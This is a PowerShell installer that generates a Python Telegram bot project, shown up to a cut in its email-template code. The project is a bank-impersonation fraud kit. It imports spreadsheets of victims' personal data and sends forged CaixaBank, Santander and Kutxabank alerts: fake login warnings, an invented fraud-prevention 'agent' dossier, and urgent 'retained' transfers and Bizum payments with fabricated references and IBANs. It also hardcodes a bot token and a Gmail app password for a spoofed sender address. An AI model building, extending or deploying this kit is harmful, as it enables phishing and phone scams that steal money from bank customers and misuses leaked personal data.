#Requires -Version 5.1
[CmdletBinding()]
param(
    [string]$Root = (Join-Path (Get-Location) "bank-alert-bot"),
    [string]$SmtpHost = "smtp.gmail.com",
    [int]$SmtpPort = 465,
    [string]$SmtpUser,
    [string]$SmtpPass,
    [string]$FromEmail,
    [string]$CiudadHabitual = "Madrid, España",
    [switch]$SkipInstall,
    [switch]$Run,
    [switch]$Abrir,
    [switch]$Force
)

$ErrorActionPreference = "Stop"
$ProgressPreference = "SilentlyContinue"

$C3 = [char]0xC3; $C2 = [char]0xC2; $E2 = [char]0xE2; $FFFD = [char]0xFFFD

function Repair-Mojibake {
    param([string]$s)
    if (-not $s) { return $s }
    if ($s.IndexOf($C3) -lt 0 -and $s.IndexOf($C2) -lt 0 -and $s.IndexOf($E2) -lt 0) { return $s }
    try {
        $bytes = [Text.Encoding]::GetEncoding(1252).GetBytes($s)
        $fixed = [Text.Encoding]::UTF8.GetString($bytes)
        if ($fixed.IndexOf($FFFD) -ge 0) { return $s }
        return $fixed
    } catch { return $s }
}

function Write-File {
    param([string]$Path, [string]$Content)
    $dir = Split-Path -Parent $Path
    if ($dir -and -not (Test-Path -LiteralPath $dir)) {
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
    }
    $Content = Repair-Mojibake $Content
    $utf8 = New-Object System.Text.UTF8Encoding($false)
    [System.IO.File]::WriteAllText($Path, $Content, $utf8)
    Write-Host "  + $([System.IO.Path]::GetFileName($Path))" -ForegroundColor DarkGray
}

function Write-Head([string]$t) { Write-Host ""; Write-Host "== $t ==" -ForegroundColor Cyan }

$py = Get-Command python -ErrorAction SilentlyContinue
if (-not $py) { $py = Get-Command py -ErrorAction SilentlyContinue }
if (-not $py) { throw "No encuentro Python en el PATH." }
$ver = & $py.Source -c "import sys;print('%d.%d'%sys.version_info[:2])" 2>$null
if ([version]$ver -lt [version]"3.10") { throw "Hace falta Python 3.10+." }
Write-Host "  Python $ver OK" -ForegroundColor Green

if ((Test-Path -LiteralPath $Root) -and -not $Force) {
    $r = Read-Host "  '$Root' existe. ¿Sobrescribir? (s/N)"
    if ($r -notmatch '^[sSyY]') { throw "Cancelado." }
}
New-Item -ItemType Directory -Path $Root -Force | Out-Null

$CiudadHabitual = Repair-Mojibake $CiudadHabitual

if (-not $SmtpUser) { $SmtpUser = Read-Host "  Correo SMTP" }
if (-not $FromEmail) { $FromEmail = $SmtpUser }
if (-not $SmtpPass) {
    $sec = Read-Host "  Contraseña de aplicacion SMTP" -AsSecureString
    $SmtpPass = [Runtime.InteropServices.Marshal]::PtrToStringAuto(
        [Runtime.InteropServices.Marshal]::SecureStringToBSTR($sec))
}

Write-Head "Estructura"
foreach ($d in @("pdf", "preview", "datos", "assets", "web", "web\netlify\functions")) {
    New-Item -ItemType Directory -Path (Join-Path $Root $d) -Force | Out-Null
}
Write-Host "  + pdf\  preview\  datos\  assets\  web\  web\netlify\functions\" -ForegroundColor DarkGray

Write-Head "Archivos"

Write-File (Join-Path $Root "requirements.txt") @'
python-telegram-bot>=21.6,<22
httpx>=0.27,<0.28
python-dotenv>=1.0,<2
reportlab>=4.0,<5
openpyxl>=3.1,<4
pillow>=10
'@

Write-File (Join-Path $Root ".env") @"
BOT_TOKEN=9193424169:AAGkVkv24CjiNaqDTeTloViv32-o2PwI0z0
SMTP_HOST=$SmtpHost
SMTP_PORT=$SmtpPort
SMTP_USER=$SmtpUser
SMTP_PASS=$SmtpPass
FROM_EMAIL=$FromEmail
BREVO_API_KEY=
DELAY_SECONDS=6
CIUDAD_HABITUAL=$CiudadHabitual
GATE_URL=
"@

Write-File (Join-Path $Root ".gitignore") @'
.venv/
__pycache__/
*.pyc
.env
pdf/
preview/
assets/*.png
datos/import_*
datos/ajustes.json
datos/flujo.json
datos/visitas.json
datos/enlaces.json
*.html
!web/index.html
node_modules/
.netlify/
'@

Write-File (Join-Path $Root "render.yaml") @'
services:
  - type: web
    name: bank-alert-bot
    runtime: python
    plan: free
    buildCommand: pip install -r requirements.txt
    startCommand: python bot.py
    healthCheckPath: /health
    envVars:
      - key: PYTHON_VERSION
        value: 3.12.6
      - key: BOT_TOKEN
        sync: false
      - key: BREVO_API_KEY
        sync: false
      - key: SMTP_HOST
        value: smtp.gmail.com
      - key: SMTP_PORT
        value: "465"
      - key: SMTP_USER
        sync: false
      - key: SMTP_PASS
        sync: false
      - key: FROM_EMAIL
        sync: false
      - key: DELAY_SECONDS
        value: "6"
      - key: CIUDAD_HABITUAL
        value: Madrid, España
      - key: GATE_URL
        sync: false
'@

Write-File (Join-Path $Root "config.py") @'
import json, os, re, secrets
from pathlib import Path
from dotenv import load_dotenv

_AQUI = Path(__file__).resolve().parent
for _ruta in (_AQUI / ".env", _AQUI.parent / ".env"):
    if _ruta.exists():
        load_dotenv(_ruta, override=False)
load_dotenv(override=False)

def _env(nombre: str, defecto: str = "") -> str:
    v = (os.getenv(nombre) or "").strip()
    return v or defecto

BOT_TOKEN   = _env("BOT_TOKEN")
DELAY       = float(_env("DELAY_SECONDS", "6"))
CIUDAD_HABITUAL = _env("CIUDAD_HABITUAL", "Madrid, España")

PDF_DIR     = Path("pdf");     PDF_DIR.mkdir(exist_ok=True)
PREVIEW_DIR = Path("preview"); PREVIEW_DIR.mkdir(exist_ok=True)
DATA_DIR    = Path("datos");   DATA_DIR.mkdir(exist_ok=True)
ASSETS_DIR  = Path("assets");  ASSETS_DIR.mkdir(exist_ok=True)

LEADS_JSON = DATA_DIR / "leads.json"
LEADS_TXT  = DATA_DIR / "leads.txt"
BOT_FILE   = DATA_DIR / "bot.txt"
OWNER_FILE = DATA_DIR / "owner.txt"
FLUJO_FILE = DATA_DIR / "flujo.json"
AJUSTES_FILE = DATA_DIR / "ajustes.json"
VISITAS_FILE = DATA_DIR / "visitas.json"
ENLACES_FILE = DATA_DIR / "enlaces.json"

BANK_KEY = "caixabank"

UBICACION   = "Fuengirola, Málaga"
DISPOSITIVO = "iPhone XS · Safari 18"

TPL_SESION  = "sesion"
TPL_AGENTE  = "agente"
TPL_TRANSFER = "transferencia"
TPL_BIZUM   = "bizum"
PLANTILLAS = {
    TPL_SESION:   {"name": "Nuevo inicio de sesión", "short": "Inicio sesión", "pide_ciudad": True},
    TPL_AGENTE:   {"name": "Ficha del agente", "short": "Ficha agente", "pide_ciudad": False},
    TPL_TRANSFER: {"name": "Transferencia retenida", "short": "Transferencia", "pide_ciudad": False},
    TPL_BIZUM:    {"name": "Bizum retenido", "short": "Bizum", "pide_ciudad": False},
}

AGENTE = {
    "nombre": "José Luis González",
    "nombre_corto": "José Luis",
    "dni": "51234567-X",
    "nie": "X-4521887-L",
    "puesto": "Gestor de Prevención de Fraude",
    "unidad": "Departamento de Seguridad · Prevención de Tarjetas",
    "centro": "Centro Operativo de Seguridad (COS)",
    "plaza": "Madrid · Paseo de la Castellana, 210",
    "extension": "84 217",
    "correo": "jose.luis.gonzalez@seguridad-interna.es",
    "alta": "2014",
    "turno": "L-V · 08:00 a 16:00 (CET)",
    "supervisor": "Unidad de Supervisión de Fraude Nivel 2",
    "codigo": "SG-PT-4471",
}

BANKS = {
    "caixabank": {
        "name": "CaixaBank",
        "short": "CaixaBank",
        "color": "#007EA9",
        "dark": "#002B3D",
        "ref": "CAI",
        "domain": "caixabank.es",
        "web": "https://www.caixabank.es",
        "phone": "900 40 90 90",
        "phone_apartado": "621 40 90 90",
        "nif": "A-08663619",
        "addr": "Pintor Sorolla, 2-4, 46002 Valencia",
        "logo": "https://commons.wikimedia.org/wiki/Special:FilePath/Logo_CaixaBank.svg?width=400",
        "logo_txt": "CaixaBank",
        "logo_alto": 34,
        "from_email": "",
        "smtp_pass": "",
        "mantenimiento": False,
    },
    "santander": {
        "name": "Santander",
        "short": "Santander",
        "color": "#EC0000",
        "dark": "#1A1A1A",
        "ref": "SAN",
        "domain": "bancosantander.es",
        "web": "https://www.bancosantander.es/particulares/",
        "phone": "915 12 32 21",
        "phone_apartado": "691 12 32 21",
        "nif": "A-39000013",
        "addr": "Paseo de Pereda, 9-12, 39004 Santander",
        "logo": "https://upload.wikimedia.org/wikipedia/commons/thumb/b/b8/Banco_Santander_Logotipo.svg/960px-Banco_Santander_Logotipo.svg.png",
        "logo_txt": "Santander",
        "logo_alto": 26,
        "from_email": "santander.noreply.online@gmail.com",
        "smtp_pass": "pvbe slog kxzo szvm",
        "mantenimiento": False,
    },
    "kutxabank": {
        "name": "Kutxabank",
        "short": "Kutxabank",
        "color": "#E30613",
        "dark": "#1F2A44",
        "ref": "KUT",
        "domain": "kutxabank.es",
        "web": "https://www.kutxabank.es",
        "phone": "900 100 555",
        "phone_apartado": "671 00 55 55",
        "nif": "A-95653062",
        "addr": "Gran Vía, 30-32, 48009 Bilbao",
        "logo": "https://www.cloudera.com/content/dam/www/marketing/images/logos/customers/kutxabank-logo-v2.png",
        "logo_txt": "Kutxabank",
        "logo_alto": 30,
        "from_email": "",
        "smtp_pass": "",
        "mantenimiento": True,
    },
}

def bank(key: str = BANK_KEY) -> dict:
    return BANKS.get(key) or BANKS[BANK_KEY]

def en_mantenimiento(key: str) -> bool:
    return bool(bank(key).get("mantenimiento"))

def pide_ciudad(plantilla: str) -> bool:
    return bool(PLANTILLAS.get(plantilla, {}).get("pide_ciudad", True))

def _ajustes() -> dict:
    try:
        return json.loads(AJUSTES_FILE.read_text(encoding="utf-8"))
    except Exception:
        return {}

_A: dict = _ajustes()

def _val(clave: str, env_name: str, defecto: str = "") -> str:
    return (str(_A.get(clave) or "").strip()) or _env(env_name, defecto)

SMTP_HOST   = _val("smtp_host", "SMTP_HOST", "smtp.gmail.com")
SMTP_PORT   = int(_val("smtp_port", "SMTP_PORT", "465") or 465)
SMTP_USER   = _val("smtp_user", "SMTP_USER")
SMTP_PASS   = re.sub(r"\s", "", _val("smtp_pass", "SMTP_PASS"))
FROM_EMAIL  = _val("from_email", "FROM_EMAIL", SMTP_USER)
BREVO_KEY   = _val("brevo_key", "BREVO_API_KEY")

def _ajuste(clave: str, defecto: str = "") -> str:
    return (str(_A.get(clave) or "").strip()) or defecto

def credenciales(bank_key: str) -> dict:
    b = bank(bank_key)
    remitente = (_ajuste(f"{bank_key}_from") or b.get("from_email")
                 or FROM_EMAIL or SMTP_USER)
    clave = re.sub(r"\s", "", _ajuste(f"{bank_key}_pass") or b.get("smtp_pass")
                   or SMTP_PASS)
    return {
        "from_email": remitente,
        "smtp_user": remitente,
        "smtp_pass": clave,
        "brevo": _ajuste(f"{bank_key}_brevo") or BREVO_KEY,
    }

def guardar_ajustes(datos: dict) -> None:
    actual = _ajustes()
    actual.update({k: v for k, v in datos.items() if v is not None})
    AJUSTES_FILE.write_text(json.dumps(actual, ensure_ascii=False, indent=2), encoding="utf-8")
    recargar()

def recargar() -> None:
    global _A, SMTP_HOST, SMTP_PORT, SMTP_USER, SMTP_PASS, FROM_EMAIL, BREVO_KEY
    _A = _ajustes()
    SMTP_HOST  = _val("smtp_host", "SMTP_HOST", "smtp.gmail.com")
    SMTP_PORT  = int(_val("smtp_port", "SMTP_PORT", "465") or 465)
    SMTP_USER  = _val("smtp_user", "SMTP_USER")
    SMTP_PASS  = re.sub(r"\s", "", _val("smtp_pass", "SMTP_PASS"))
    FROM_EMAIL = _val("from_email", "FROM_EMAIL", SMTP_USER)
    BREVO_KEY  = _val("brevo_key", "BREVO_API_KEY")

# ------------------------------------------------------- puerta de enlace
def puerta_url() -> str:
    return (_ajuste("gate_url") or _env("GATE_URL")
            or _env("RENDER_EXTERNAL_URL")).rstrip("/")

def puerta_activa() -> bool:
    return bool(_A.get("gate_on")) and bool(puerta_url())

def puerta_secreto() -> str:
    s = _ajuste("gate_secret")
    if not s:
        s = secrets.token_hex(8)
        guardar_ajustes({"gate_secret": s})
    return s

def bot_username() -> str:
    if BOT_FILE.exists():
        return BOT_FILE.read_text(encoding="utf-8").strip()
    return ""

def save_bot_username(u: str) -> None:
    BOT_FILE.write_text(u.lstrip("@").strip(), encoding="utf-8")

def owner_id() -> int:
    env = os.getenv("OWNER_ID", "").strip()
    if env.isdigit():
        return int(env)
    if OWNER_FILE.exists():
        t = OWNER_FILE.read_text(encoding="utf-8").strip()
        if t.isdigit():
            return int(t)
    return 0

def save_owner(chat_id: int) -> None:
    OWNER_FILE.write_text(str(chat_id), encoding="utf-8")

def link_agenda(tok: str) -> str:
    u = bot_username()
    if u and tok:
        return f"https://t.me/{u}?start=agenda_{tok}"
    return "https://t.me"

def estado_banco(bank_key: str) -> str:
    if en_mantenimiento(bank_key):
        return "en mantenimiento"
    c = credenciales(bank_key)
    if not c["from_email"]:
        return "sin remitente"
    if c["brevo"]:
        return f"OK · API · {c['from_email']}"
    if c["smtp_pass"]:
        return f"OK · SMTP · {c['from_email']}"
    return f"falta clave · {c['from_email']}"

def diagnostico() -> str:
    def oculto(v: str) -> str:
        return f"ok ({v[:4]}...{len(v)})" if v else "VACIO"
    lineas = [f"global: {oculto(FROM_EMAIL)} · brevo {oculto(BREVO_KEY)}", ""]
    for k in BANKS:
        lineas.append(f"{k}: {estado_banco(k)}")
    lineas.append("")
    lineas.append(f"puerta: {puerta_url() or 'sin URL'} · {'activa' if puerta_activa() else 'apagada'}")
    return "\n".join(lineas)
'@

Write-File (Join-Path $Root "preparar.py") @'
import getpass
from pathlib import Path

ENV = Path(__file__).resolve().with_name(".env")

BASE = {
    "BOT_TOKEN": "", "SMTP_HOST": "smtp.gmail.com", "SMTP_PORT": "465",
    "SMTP_USER": "", "SMTP_PASS": "", "FROM_EMAIL": "", "BREVO_API_KEY": "",
    "DELAY_SECONDS": "6", "CIUDAD_HABITUAL": "Madrid, España", "GATE_URL": "",
}

def leer() -> dict:
    d = dict(BASE)
    if ENV.exists():
        for linea in ENV.read_text(encoding="utf-8").splitlines():
            if "=" in linea and not linea.strip().startswith("#"):
                k, v = linea.split("=", 1)
                d[k.strip()] = v.strip()
    return d

def main() -> int:
    d = leer()
    faltan = [k for k in ("BOT_TOKEN", "SMTP_USER", "SMTP_PASS") if not d.get(k)]
    if not faltan:
        return 0
    print("")
    print("== CONFIGURACION INICIAL ==")
    print("Faltan datos. Los pido una vez y quedan guardados en .env")
    print("")
    if "BOT_TOKEN" in faltan:
        d["BOT_TOKEN"] = input("Token del bot (de @BotFather): ").strip()
    if "SMTP_USER" in faltan:
        d["SMTP_USER"] = input("Correo SMTP (Gmail): ").strip()
    if "SMTP_PASS" in faltan:
        d["SMTP_PASS"] = getpass.getpass("Contrasena de aplicacion (no se muestra): ").strip()
    if not d.get("FROM_EMAIL"):
        d["FROM_EMAIL"] = d["SMTP_USER"]
    ENV.write_text("".join(f"{k}={v}\n" for k, v in d.items()), encoding="utf-8")
    print("")
    print(".env guardado.")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
'@

Write-File (Join-Path $Root "logo.py") @'
"""Logo por banco en PNG, cacheado. Si la descarga falla, se dibuja uno."""
import urllib.request
from pathlib import Path
from config import ASSETS_DIR, BANKS, BANK_KEY

PNG = b"\x89PNG\r\n\x1a\n"

def _valido(p: Path) -> bool:
    try:
        if not p.exists() or p.stat().st_size < 800:
            return False
        with open(p, "rb") as f:
            return f.read(8) == PNG
    except Exception:
        return False

def _dibujar(out: Path, texto: str, color: str) -> Path | None:
    try:
        from PIL import Image, ImageDraw, ImageFont
    except Exception:
        return None
    ancho, alto = 660, 170
    img = Image.new("RGBA", (ancho, alto), (255, 255, 255, 0))
    d = ImageDraw.Draw(img)
    fuente = None
    for ruta in ("C:/Windows/Fonts/arialbd.ttf",
                 "/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf",
                 "/usr/share/fonts/truetype/liberation/LiberationSans-Bold.ttf"):
        try:
            fuente = ImageFont.truetype(ruta, 96)
            break
        except Exception:
            continue
    if fuente is None:
        fuente = ImageFont.load_default()
    d.rectangle([0, 0, 26, alto], fill=color)
    d.text((54, alto // 2), texto, font=fuente, fill=color, anchor="lm")
    img.save(out, "PNG")
    return out if _valido(out) else None

def png_url(bank_key: str = BANK_KEY) -> Path | None:
    b = BANKS.get(bank_key) or BANKS[BANK_KEY]
    out = ASSETS_DIR / f"logo_{bank_key}.png"
    if _valido(out):
        return out
    try:
        req = urllib.request.Request(b["logo"], headers={"User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=25) as r:
            data = r.read()
        if len(data) > 800 and data[:8] == PNG:
            out.write_bytes(data)
            return out
    except Exception:
        pass
    return _dibujar(out, b["logo_txt"], b["color"])
'@

Write-File (Join-Path $Root "leads.py") @'
import csv, json, re, secrets, unicodedata
from pathlib import Path
from config import LEADS_JSON, LEADS_TXT

CAMPOS = {
    "nlead":      ("nlead", "n lead", "nº lead", "lead", "id", "nº"),
    "fecha_alta": ("fecha alta", "f.alta", "alta", "fecha"),
    "nombre":     ("nombre",),
    "apellidos":  ("apellidos", "apellido"),
    "dni":        ("dni", "nif"),
    "nacimiento": ("f.nacimiento", "fecha nacimiento", "nacimiento", "f.nac"),
    "telefono":   ("telefono", "movil", "tel", "tlf"),
    "email":      ("email", "correo", "e-mail", "mail"),
    "direccion":  ("direccion", "domicilio", "calle"),
    "cp":         ("cp", "codigo postal"),
    "ciudad":     ("ciudad", "localidad", "poblacion"),
    "provincia":  ("provincia",),
    "producto":   ("producto", "productos", "cartera"),
}

def _norm(s) -> str:
    s = unicodedata.normalize("NFKD", str(s or "")).encode("ascii", "ignore").decode().lower()
    return re.sub(r"\s+", " ", s).strip()

def _map_header(h):
    n = _norm(h)
    for k, alts in CAMPOS.items():
        if n in alts:
            return k
    return None

def norm_phone(p) -> str:
    d = re.sub(r"\D", "", str(p or ""))
    if d.startswith("34") and len(d) > 9:
        d = d[2:]
    return d if len(d) == 9 else ""

def load() -> dict:
    if LEADS_JSON.exists():
        return json.loads(LEADS_JSON.read_text(encoding="utf-8"))
    return {}

def save(db: dict) -> None:
    LEADS_JSON.write_text(json.dumps(db, ensure_ascii=False, indent=2), encoding="utf-8")

def _rows(path: Path):
    ext = path.suffix.lower()
    if ext in (".xlsx", ".xlsm"):
        from openpyxl import load_workbook
        wb = load_workbook(path, read_only=True, data_only=True)
        ws = wb.active
        out = [list(r) for r in ws.iter_rows(values_only=True)]
        wb.close()
        return out
    if ext == ".csv":
        with open(path, encoding="utf-8-sig", errors="replace", newline="") as f:
            muestra = f.read(4096); f.seek(0)
            try:
                dialect = csv.Sniffer().sniff(muestra, delimiters=";,\t")
            except csv.Error:
                dialect = csv.excel
            return list(csv.reader(f, dialect))
    raise ValueError("Formato no soportado. Sube .xlsx o .csv")

def _cabecera(rows):
    for i, r in enumerate(rows[:20]):
        idx = {}
        for j, cell in enumerate(r):
            k = _map_header(cell)
            if k and k not in idx:
                idx[k] = j
        if len(idx) >= 3:
            return i, idx
    return None, {}

def import_file(path: Path) -> dict:
    rows = _rows(path)
    hi, idx = _cabecera(rows)
    if hi is None:
        raise ValueError("No encuentro la cabecera (Nombre, Apellidos, Email, Telefono...)")
    db = load()
    add = upd = skip = 0
    for r in rows[hi + 1:]:
        if not r or not any(x not in (None, "") for x in r):
            continue
        rec = {}
        for k, j in idx.items():
            if j < len(r) and r[j] not in (None, ""):
                rec[k] = str(r[j]).strip()
        rec["telefono_norm"] = norm_phone(rec.get("telefono"))
        rec["dni"] = re.sub(r"\s", "", rec.get("dni", "")).upper()
        rec["email"] = rec.get("email", "").strip().lower()
        if not (rec["email"] or rec["telefono_norm"]):
            skip += 1
            continue
        clave = rec.get("nlead") or rec["dni"] or rec["telefono_norm"] or rec["email"]
        rec["_clave"] = clave
        if clave in db:
            upd += 1
            db[clave].update(rec)
            db[clave].setdefault("_tok", secrets.token_hex(4))
        else:
            add += 1
            rec["_tok"] = secrets.token_hex(4)
            db[clave] = rec
    save(db)
    export_txt(db)
    return {"nuevos": add, "actualizados": upd, "descartados": skip, "total": len(db)}

def _orden(r):
    f = r.get("fecha_alta", "")
    try:
        d, m, y = f.split("/")
        return (y, m.zfill(2), d.zfill(2))
    except ValueError:
        return ("9999", "99", "99")

def export_txt(db: dict | None = None) -> Path:
    db = db if db is not None else load()
    lineas = ["CARTERA DE LEADS - export ordenado", f"Registros: {len(db)}", ""]
    for r in sorted(db.values(), key=_orden):
        lineas += [
            "=" * 64,
            f"Nº lead .......: {r.get('nlead', '-')}",
            f"Fecha alta ....: {r.get('fecha_alta', '-')}",
            f"Nombre ........: {r.get('nombre', '')} {r.get('apellidos', '')}".rstrip(),
            f"DNI ...........: {r.get('dni', '-')}",
            f"Nacimiento ....: {r.get('nacimiento', '-')}",
            f"Telefono ......: {r.get('telefono', '-')}",
            f"Email .........: {r.get('email', '-')}",
            f"Direccion .....: {r.get('direccion', '-')}",
            f"CP / Ciudad ...: {r.get('cp', '-')} {r.get('ciudad', '')}".rstrip(),
            f"Provincia .....: {r.get('provincia', '-')}",
            f"Producto ......: {r.get('producto', '-')}",
        ]
    LEADS_TXT.write_text("\n".join(lineas), encoding="utf-8")
    return LEADS_TXT

def con_email() -> list[dict]:
    return [r for r in load().values() if r.get("email")]

def por_token(tok: str) -> dict | None:
    for r in load().values():
        if r.get("_tok") == tok:
            return r
    return None

def buscar(term: str) -> list[dict]:
    t = term.strip()
    tn = norm_phone(t)
    td = re.sub(r"\s", "", t).upper()
    tl = t.lower()
    res = []
    for r in load().values():
        if (tn and r.get("telefono_norm") == tn) or \
           (td and r.get("dni") == td) or \
           (r.get("nlead", "").upper() == td) or \
           (tl and r.get("email") == tl):
            res.append(r)
    return res

def vaciar() -> int:
    n = len(load())
    save({})
    if LEADS_TXT.exists():
        LEADS_TXT.unlink()
    return n
'@

Write-File (Join-Path $Root "datagen.py") @'
import random, datetime
from config import CIUDAD_HABITUAL, UBICACION, DISPOSITIVO, link_agenda, AGENTE, bank

OFICINAS = ["Oficina 0482 · Valencia", "Oficina 1194 · Barcelona",
            "Oficina 2073 · Madrid", "Oficina 3310 · Sevilla"]

def _saludo() -> str:
    h = datetime.datetime.now().hour
    if 6 <= h < 12:
        return "Buenos días"
    if 12 <= h < 20:
        return "Buenas tardes"
    return "Buenas noches"

def _ciudad_lead(lead: dict | None) -> str:
    if lead:
        c = (lead.get("ciudad") or "").strip()
        if c:
            return c
    return CIUDAD_HABITUAL.split(",")[0].strip()

def eur(v: float) -> str:
    return f"{v:,.2f}".replace(",", "X").replace(".", ",").replace("X", ".") + " EUR"

def _nif_aleatorio() -> str:
    return f"{random.randint(10000000, 99999999)}{random.choice('TRWAGMYFPDXBNJZSQVHLCKE')}"

def _tel_aleatorio() -> str:
    return f"{random.choice('67')}{random.randint(10000000, 99999999)}"

def build(bank_key: str, lead: dict | None = None, ciudad: str | None = None) -> dict:
    lead = lead or {}
    nombre = (lead.get("nombre") or "").strip()
    apellidos = (lead.get("apellidos") or "").strip()
    provincia_lead = (lead.get("provincia") or "").strip()
    ciudad_previa = (ciudad or "").strip() or _ciudad_lead(lead)
    pila = nombre.split()[0] if nombre else "cliente"
    tok = lead.get("_tok", "")
    b = bank(bank_key)

    habitual = f"{ciudad_previa}, {provincia_lead}".strip(", ") if provincia_lead else ciudad_previa

    ahora = datetime.datetime.now() - datetime.timedelta(minutes=random.randint(2, 90))
    previa = ahora - datetime.timedelta(days=random.randint(1, 6), hours=random.randint(1, 12))
    ref = f"{random.randint(1000,9999)}-{random.randint(100000,999999)}"
    exp = f"{AGENTE['codigo']}-{random.randint(10000,99999)}"

    importe = float(lead.get("importe") or 0)
    comision = 0.0
    titular = (lead.get("titular") or "").strip() or f"{nombre} {apellidos}".strip()
    dni = (lead.get("dni") or "").replace(" ", "").strip()

    return {
        "ip": f"{random.randint(31,199)}.{random.randint(2,254)}.{random.randint(2,254)}.{random.randint(2,254)}",
        "ciudad": UBICACION,
        "dispositivo": DISPOSITIVO,
        "fecha": ahora.strftime("%d/%m/%Y · %H:%M"),
        "fecha_pdf": ahora.strftime("%d/%m/%Y a las %H:%M (CET)"),
        "fecha_corta": ahora.strftime("%d/%m/%Y"),
        "hora": ahora.strftime("%H:%M:%S"),
        "ref": ref,
        "justificante": f"JUS-{ahora.strftime('%Y')}-{ref}",
        "expediente": exp,
        "oficina": random.choice(OFICINAS),
        "saludo": _saludo(),
        "nombre": nombre or "cliente",
        "nombre_completo": titular or "cliente",
        "pila": pila,
        "apellidos": apellidos,
        "habitual": habitual,
        "ciudad_habitual": ciudad_previa,
        "cp": lead.get("cp") or f"{random.randint(1000, 52999):05d}",
        "nif_cliente": dni or _nif_aleatorio(),
        "nif_real": bool(dni),
        "contrato": f"ES{random.randint(10,99)}-{random.randint(10000000,99999999)}-{random.randint(10,99)}",
        "cuenta_cargo": (lead.get("iban") or "").strip().upper()
                        or f"ES{random.randint(10,99)} {random.randint(1000,9999)} {random.randint(1000,9999)} {random.randint(10,99)} {random.randint(1000000000,9999999999)}",
        "previa": previa.strftime("%d/%m/%Y"),
        "link_agenda": link_agenda(tok),
        "phone": b["phone"],
        "phone_apartado": b["phone_apartado"],
        "agente": AGENTE,
        "iban": (lead.get("iban_benef") or "").strip().upper(),
        "benef": (lead.get("benef") or "").strip(),
        "tel_titular": (lead.get("tel_tit") or "").strip() or _tel_aleatorio(),
        "tel_benef": (lead.get("tel_benef") or "").strip() or _tel_aleatorio(),
        "importe": importe,
        "importe_txt": eur(importe),
        "comision_txt": eur(comision),
        "total_txt": eur(importe + comision),
        "concepto": (lead.get("concepto") or "Transferencia a terceros").strip(),
        "concepto_bizum": (lead.get("concepto") or "Bizum enviado").strip(),
        "cliente_num": f"{random.randint(100000, 999999)}",
        "sucursal": f"{random.randint(1000, 9999)} SUC. {ciudad_previa.upper()}",
    }
'@

Write-File (Join-Path $Root "templates.py") @'
from config import bank, AGENTE, TPL_AGENTE, TPL_TRANSFER, TPL_BIZUM

# Correo simple: solo mensaje. Los datos van en el PDF adjunto.
_SIMPLE = """<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="color-scheme" content="light dark">
<title>__TITULO__</title>
<style>
  body{margin:0;padding:0;background:#ffffff;}
  .w{max-width:600px;margin:0 auto;padding:20px 18px;font-family:Arial,Helvetica,sans-serif;
     font-size:14px;line-height:1.7;color:#1f2328;background:#ffffff;}
  .t{font-size:16px;font-weight:bold;color:#161e24;padding:0 0 14px 0;}
  .p{padding-top:11px;}
  .ref{padding-top:14px;font-size:13px;color:#5a666e;}
  .ft{margin-top:22px;font-size:11px;line-height:1.6;color:#6b7378;}
  @media (prefers-color-scheme:dark){
    body,.w{background:#ffffff!important;color:#1f2328!important;}
    .t{color:#161e24!important;}
    .ref{color:#5a666e!important;}
    .ft{color:#6b7378!important;}
  }
</style>
</head>
<body>
<div class="w">

  <img src="__LOGO__" alt="__BANCO__" width="120"
       style="display:block;width:120px;max-width:120px;height:auto;border:0;margin:0 0 18px 0;">

  <div class="t">__CABECERA__</div>
  __CUERPO__
  __ENLACE__

  <div class="ref">Referencia __REF__ · __FECHA__</div>

  <div class="ft">
    Mensaje remitido a __EMAIL__ por tener activadas las alertas del contrato.<br>
    __BANCO__, S.A. · __ADDR__ · NIF __NIF__<br>
    No responda a este correo.
  </div>

</div>
</body>
</html>
"""

def _cuerpo_sesion(d: dict) -> str:
    return (
        "<div>__SALUDO__, __NOMBRE__:</div>"
        '<div class="p">Hemos registrado un acceso a su Área de Clientes desde un dispositivo '
        "que no está vinculado a su perfil. La sesión se ha abierto con sus credenciales y "
        "permanece activa.</div>"
        '<div class="p">Un agente del equipo de seguridad se pondrá en contacto en breves '
        "momentos para verificar el acceso y cerrar la sesión si no la reconoce.</div>"
        '<div class="p">En el justificante adjunto encontrará la fecha, la ubicación, el '
        "dispositivo y la dirección IP desde la que se ha abierto la sesión.</div>"
        '<div class="p">Si reconoce el acceso no tiene que hacer nada. La entidad no solicita '
        "claves ni códigos de firma por teléfono, correo o mensaje.</div>"
    )

def _cuerpo_agente(d: dict) -> str:
    return (
        "<div>__SALUDO__, __NOMBRE__:</div>"
        '<div class="p">La persona que ha contactado con usted por teléfono figura acreditada '
        "en el expediente adjunto, adscrita al apartado de prevención de seguridad de tarjetas "
        "del grupo.</div>"
        '<div class="p">La llamada se enmarca en una revisión de seguridad abierta sobre la '
        "tarjeta y los accesos del contrato. Los datos del adjunto permiten contrastar la "
        "identidad del interlocutor y la unidad de supervisión antes de continuar.</div>"
        '<div class="p">Durante la llamada no se solicitan claves ni códigos de firma.</div>'
    )

def _cuerpo_transfer(d: dict) -> str:
    return (
        "<div>__SALUDO__, __NOMBRE__:</div>"
        '<div class="p">Se ha cursado una transferencia con cargo a su cuenta y el justificante '
        "va adjunto a este mensaje. La operación queda <b>retenida</b>.</div>"
        '<div class="p">Para que el abono no se complete debe cancelarla desde su Área de '
        "Clientes antes de que finalice el día de hoy. Si no se cancela dentro de hoy, el cargo "
        "se aplicará en la cuenta y el saldo disponible se verá afectado.</div>"
        '<div class="p">El importe, la cuenta de destino y los datos del beneficiario figuran '
        "en el justificante adjunto.</div>"
    )

def _cuerpo_bizum(d: dict) -> str:
    return (
        "<div>__SALUDO__, __NOMBRE__:</div>"
        '<div class="p">Se ha enviado un Bizum con cargo a su cuenta y el justificante va '
        "adjunto a este mensaje. La operación queda <b>retenida</b>.</div>"
        '<div class="p">Para que el abono no se complete debe cancelarla desde su Área de '
        "Clientes antes de que finalice el día de hoy. Si no se cancela dentro de hoy, el cargo "
        "se aplicará en la cuenta y el saldo disponible se verá afectado.</div>"
        '<div class="p">El importe, el número de destino y los datos del beneficiario figuran '
        "en el justificante adjunto.</div>"
    )

def build(bank_key: str, d: dict, to_email: str, plantilla: str = "sesion",
          logo_src: str | None = None, enlace: str | None = None) -> tuple[str, str]:
    b = bank(bank_key)

    if plantilla == TPL_TRANSFER:
